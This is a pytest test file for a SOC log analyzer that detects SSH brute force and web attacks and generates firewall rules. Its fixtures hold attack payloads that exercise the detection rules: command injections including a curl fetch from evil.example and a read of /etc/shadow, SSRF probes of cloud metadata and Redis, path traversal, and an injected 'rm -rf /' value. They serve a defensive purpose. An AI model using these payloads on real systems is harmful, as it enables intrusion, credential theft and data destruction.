from pathlib import Path

import pytest

SAMPLE = Path(__file__).resolve().parent.parent / "projects/siber-akinci/samples/sample_logs.txt"


def fail(ip, second, user="root"):
    ts = f"13:{second // 60:02d}:{second % 60:02d}"
    return f"Nov 29 {ts} srv sshd[1]: Failed password for {user} from {ip} port 22 ssh2"


def analyze(akinci, lines, **kwargs):
    events = [e for e in map(akinci.parse_line, lines) if e]
    return akinci.ThreatAnalyzer(**kwargs).analyze(events)


def test_parse_ssh_lines(akinci):
    e = akinci.parse_line("Nov 29 13:55:01 srv sshd[1]: Failed password for invalid user admin from 1.2.3.4 port 22",
                          year=2026)
    assert (e.kind, e.source_ip, e.user) == ("auth_fail", "1.2.3.4", "admin")
    assert (e.timestamp.year, e.timestamp.hour, e.timestamp.second) == (2026, 13, 1)
    ok = akinci.parse_line("Nov 29 13:55:09 srv sshd[1]: Accepted publickey for deploy from 10.0.0.2 port 22 ssh2")
    assert (ok.kind, ok.user) == ("auth_ok", "deploy")


def test_parse_access_line(akinci):
    e = akinci.parse_line('5.6.7.8 - - [29/Nov/2026:14:15:01 +0300] "GET /a?b=1 HTTP/1.1" 404 10')
    assert (e.kind, e.source_ip, e.path, e.status) == ("http", "5.6.7.8", "/a?b=1", 404)
    assert e.timestamp.minute == 15


def test_unrelated_lines_are_skipped(akinci):
    assert akinci.parse_line("Nov 29 13:55:01 srv cron[1]: job started") is None
    assert akinci.parse_line("") is None


def test_bruteforce_detected_within_window(akinci):
    (finding,) = analyze(akinci, [fail("1.1.1.1", s) for s in range(0, 50, 10)])
    assert (finding.kind, finding.severity, finding.evidence_count) == ("bruteforce", "high", 5)


def test_slow_failures_are_not_bruteforce(akinci):
    assert analyze(akinci, [fail("1.1.1.1", s) for s in range(0, 1500, 300)]) == []


def test_few_failures_then_success_is_benign(akinci):
    lines = [fail("10.0.0.5", 0, "yunus"),
             "Nov 29 13:00:09 srv sshd[1]: Accepted password for yunus from 10.0.0.5 port 22 ssh2"]
    assert analyze(akinci, lines) == []


def test_success_after_bruteforce_is_critical(akinci):
    lines = [fail("1.1.1.1", s) for s in range(6)]
    lines.append("Nov 29 13:00:30 srv sshd[1]: Accepted password for root from 1.1.1.1 port 22 ssh2")
    (finding,) = analyze(akinci, lines)
    assert (finding.kind, finding.severity) == ("bruteforce_success", "critical")


def test_web_attack_signatures(akinci):
    def req(path):
        return f'9.9.9.9 - - [29/Nov/2026:14:15:01 +0300] "GET {path} HTTP/1.1" 200 10'

    found = {f.kind for f in analyze(akinci, [
        req("/p?id=1%27%20UNION%20SELECT%20a,b%20FROM%20users--"),
        req("/d?file=..%2F..%2Fetc%2Fpasswd"),
        req("/s?q=%3Cscript%3Ealert(1)%3C/script%3E"),
    ])}
    assert found == {"sql_injection", "path_traversal", "xss"}
    assert analyze(akinci, [req("/products?id=42&sort=price"), req("/union-select-guide.html")]) == []


def test_recon_scan_threshold(akinci):
    def lines(n):
        return [f'7.7.7.7 - - [29/Nov/2026:14:15:01 +0300] "GET /x{i} HTTP/1.1" 404 10' for i in range(n)]

    assert analyze(akinci, lines(9)) == []
    (finding,) = analyze(akinci, lines(10))
    assert (finding.kind, finding.severity) == ("web_recon", "medium")


def test_sample_log_end_to_end(akinci, capsys):
    findings = akinci.analyze_file(SAMPLE)
    assert findings[0].severity == "critical" and findings[0].source_ip == "203.0.113.45"
    by_ip = {(f.source_ip, f.kind) for f in findings}
    assert ("198.51.100.7", "bruteforce") in by_ip
    assert ("198.51.100.200", "web_recon") in by_ip
    assert not any(ip.startswith("10.") for ip, _ in by_ip)

    assert akinci.main([str(SAMPLE), "--json", "--fail-on", "critical"]) == 1
    assert '"bruteforce_success"' in capsys.readouterr().out
    assert akinci.main([str(SAMPLE)]) == 0


def test_llm_unreachable_returns_none(akinci):
    client = akinci.OllamaClient(host="http://127.0.0.1:9", timeout=1)
    assert client.summarize([]) is None


def test_command_injection_signatures(akinci):
    def req(path):
        return f'8.8.4.4 - - [29/Nov/2026:14:15:01 +0300] "GET {path} HTTP/1.1" 200 10'

    attacks = [
        req("/ping?host=8.8.8.8%3Bid"),
        req("/ping?host=8.8.8.8&&whoami"),
        req("/ping?host=8.8.8.8||curl%20http://evil.example/s.sh"),
        req("/ping?host=8.8.8.8|bash"),
        req("/run?arg=%24(uname%20-a)"),
        req("/run?arg=%60cat%20/etc/shadow%60"),
    ]
    (finding,) = analyze(akinci, attacks)
    assert (finding.kind, finding.mitre, finding.severity) == ("command_injection", "T1059.004", "high")
    assert finding.evidence_count == len(attacks)

    benign = [
        req("/api/items?cat=books&id=42&sort=asc"),
        req("/docs/bash-scripting-intro"),
    ]
    assert analyze(akinci, benign) == []


def test_ssrf_signatures(akinci):
    def req(path):
        return f'4.4.4.4 - - [29/Nov/2026:14:15:01 +0300] "GET {path} HTTP/1.1" 200 10'

    attacks = [
        req("/fetch?url=http%3A%2F%2F169.254.169.254%2Flatest%2Fmeta-data%2Fiam%2F"),
        req("/proxy?target=http://127.0.0.1:8080/admin"),
        req("/avatar?src=https://localhost/internal/status"),
        req("/hook?ep=http://0.0.0.0:5000/metrics"),
        req("/read?uri=file://localhost/etc/hosts"),
        req("/cache?dest=gopher://127.0.0.1:6379/_INFO"),
    ]
    (finding,) = analyze(akinci, attacks)
    assert (finding.kind, finding.mitre, finding.severity) == ("ssrf", "T1190", "high")
    assert finding.evidence_count == len(attacks)

    benign = [
        req("/share?url=https://example.com/blog/post-1"),
        req("/about/localhost-guide"),
    ]
    assert analyze(akinci, benign) == []


def test_generate_firewall_rules_all_backends(akinci):
    findings = [
        akinci.Finding("critical", "bruteforce_success", "203.0.113.45", "T1110", "s1", "r1", 6),
        akinci.Finding("high", "sql_injection", "198.51.100.7", "T1190", "s2", "r2", 2),
        akinci.Finding("high", "xss", "203.0.113.45", "T1059.007", "s3", "r3", 1),
        akinci.Finding("medium", "web_recon", "198.51.100.200", "T1595", "s4", "r4", 12),
        akinci.Finding("low", "info", "192.0.2.55", "T1595", "s5", "r5", 1),
    ]

    assert akinci.generate_firewall_rules(findings, backend="iptables") == [
        "iptables -A INPUT -s 203.0.113.45 -j DROP",
        "iptables -A INPUT -s 198.51.100.7 -j DROP",
    ]
    assert akinci.generate_firewall_rules(findings, backend="ufw") == [
        "ufw deny from 203.0.113.45 to any",
        "ufw deny from 198.51.100.7 to any",
    ]
    assert akinci.generate_firewall_rules(findings, backend="nftables") == [
        "nft add rule inet filter input ip saddr 203.0.113.45 drop",
        "nft add rule inet filter input ip saddr 198.51.100.7 drop",
    ]
    assert akinci.generate_firewall_rules(findings, backend="fail2ban") == [
        "fail2ban-client set sshd banip 203.0.113.45",
        "fail2ban-client set sshd banip 198.51.100.7",
    ]

    med_rules = akinci.generate_firewall_rules(findings, backend="ufw", min_severity="medium")
    assert len(med_rules) == 3 and "198.51.100.200" in med_rules[2]

    ipv6 = [akinci.Finding("high", "ssrf", "2001:db8::bad", "T1190", "s", "r", 1)]
    assert akinci.generate_firewall_rules(ipv6, backend="nftables") == [
        "nft add rule inet filter input ip6 saddr 2001:db8::bad drop",
    ]

    with pytest.raises(ValueError):
        akinci.generate_firewall_rules(findings, backend="pf")
    with pytest.raises(ValueError):
        akinci.generate_firewall_rules(findings, backend="iptables", min_severity="severe")


def test_format_cef_and_escaping(akinci):
    finding = akinci.Finding(
        severity="critical",
        kind="command_injection",
        source_ip="203.0.113.99",
        mitre="T1059.004",
        summary="Komut | enjeksiyonu\ndenemesi",
        recommendation="WAF kuralı key=val uygula",
        evidence_count=3,
    )
    cef = akinci.format_cef(finding)
    assert cef.startswith("CEF:0|AutonomousFounders|SiberAkinci|1.0|command_injection|")
    assert "\n" not in cef
    assert r"Komut \| enjeksiyonu denemesi|10|" in cef
    assert "src=203.0.113.99" in cef
    assert "cnt=3" in cef
    assert "cs1=T1059.004 cs1Label=MITREAttackID" in cef
    assert r"cs2=WAF kuralı key\=val uygula cs2Label=Recommendation" in cef


def test_follow_lines_incremental_stream(akinci):
    stream = [
        *[fail("1.1.1.1", s) for s in range(5)],
        "Nov 29 13:00:06 srv cron[1]: job started",
        fail("1.1.1.1", 7),
        "Nov 29 13:00:15 srv sshd[1]: Accepted password for root from 1.1.1.1 port 22 ssh2",
        '4.4.4.4 - - [29/Nov/2026:14:15:01 +0300] "GET /f?u=http://169.254.169.254/ HTTP/1.1" 200 10',
    ]
    it = akinci.follow_lines(iter(stream))
    emitted = list(it)
    summary = [(f.source_ip, f.kind, f.severity, f.evidence_count) for f in emitted]
    assert summary == [
        ("1.1.1.1", "bruteforce", "high", 5),
        ("1.1.1.1", "bruteforce", "high", 6),
        ("1.1.1.1", "bruteforce_success", "critical", 6),
        ("4.4.4.4", "ssrf", "high", 1),
    ]


def test_cli_cef_and_firewall_options(akinci, capsys):
    assert akinci.main([str(SAMPLE), "--cef"]) == 0
    cef_lines = capsys.readouterr().out.strip().splitlines()
    assert len(cef_lines) >= 3
    assert all(line.startswith("CEF:0|AutonomousFounders|SiberAkinci|1.0|") for line in cef_lines)
    assert any("src=203.0.113.45" in line for line in cef_lines)

    expected_prefixes = {
        "iptables": "iptables -A INPUT -s ",
        "ufw": "ufw deny from ",
        "nftables": "nft add rule inet filter input ip saddr ",
        "fail2ban": "fail2ban-client set sshd banip ",
    }
    for backend, prefix in expected_prefixes.items():
        assert akinci.main([str(SAMPLE), "--firewall", backend]) == 0
        rules = capsys.readouterr().out.strip().splitlines()
        assert rules and all(r.startswith(prefix) for r in rules)
        joined = "\n".join(rules)
        assert "203.0.113.45" in joined and "198.51.100.7" in joined
        assert "198.51.100.200" not in joined
        assert "10." not in joined


def test_path_traversal_etc_passwd_and_firewall_ip_validation(akinci):
    lines = [
        '9.9.9.9 - - [29/Nov/2026:14:15:01 +0300] "GET /etc/passwd HTTP/1.1" 404 10',
        '9.9.9.8 - - [29/Nov/2026:14:15:02 +0300] "GET /..\\\\windows/win.ini HTTP/1.1" 404 10',
    ]
    events = [e for e in map(akinci.parse_line, lines) if e]
    findings = akinci.ThreatAnalyzer().analyze(events)
    assert {(f.source_ip, f.kind) for f in findings} >= {
        ("9.9.9.9", "path_traversal"),
        ("9.9.9.8", "path_traversal"),
    }

    bad_finding = akinci.Finding("high", "ssrf", "1.2.3.4;rm -rf /", "T1190", "s", "r", 1)
    assert akinci.generate_firewall_rules([bad_finding], backend="iptables") == []


def test_bruteforce_success_respects_window(akinci):
    ok_line = "Nov 29 13:10:03 srv sshd[1]: Accepted password for root from 7.7.7.7 port 22 ssh2"
    events = [
        akinci.parse_line(fail("7.7.7.7", 0), year=2026),
        akinci.parse_line(fail("7.7.7.7", 2), year=2026),
        akinci.parse_line("Nov 29 13:10:00 srv sshd[1]: Failed password for root from 7.7.7.7 port 22 ssh2", year=2026),
        akinci.parse_line("Nov 29 13:10:01 srv sshd[1]: Failed password for root from 7.7.7.7 port 22 ssh2", year=2026),
        akinci.parse_line("Nov 29 13:10:02 srv sshd[1]: Failed password for root from 7.7.7.7 port 22 ssh2", year=2026),
        akinci.parse_line(ok_line, year=2026),
    ]
    findings = akinci.ThreatAnalyzer(bruteforce_threshold=5, window_seconds=60).analyze(events)
    assert not any(f.kind == "bruteforce_success" for f in findings)


def test_cli_report_md(akinci, capsys):
    assert akinci.main([str(SAMPLE), "--report-md"]) == 0
    md = capsys.readouterr().out
    assert "# Siber-Akıncı SOC Olay Özeti" in md
    assert "T1110" in md
